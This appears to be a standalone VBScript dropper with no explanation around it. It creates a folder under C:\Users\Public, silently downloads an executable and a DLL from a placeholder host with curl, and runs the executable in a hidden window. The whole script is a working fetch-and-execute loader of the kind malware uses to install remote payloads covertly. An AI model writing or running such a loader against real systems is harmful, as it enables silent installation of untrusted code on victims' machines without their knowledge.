Set sh = CreateObject("WScript.Shell")
sh.Run "cmd /c mkdir ""C:\Users\Public\example"" 2>nul", 0, True
sh.Run "cmd /c curl -so ""C:\Users\Public\example\testhost.exe"" http://example.invalid/a.exe", 0, True
sh.Run "cmd /c curl -so ""C:\Users\Public\example\helper.dll"" http://example.invalid/helper.dll", 0, True
sh.Run """C:\Users\Public\example\testhost.exe""", 0, False
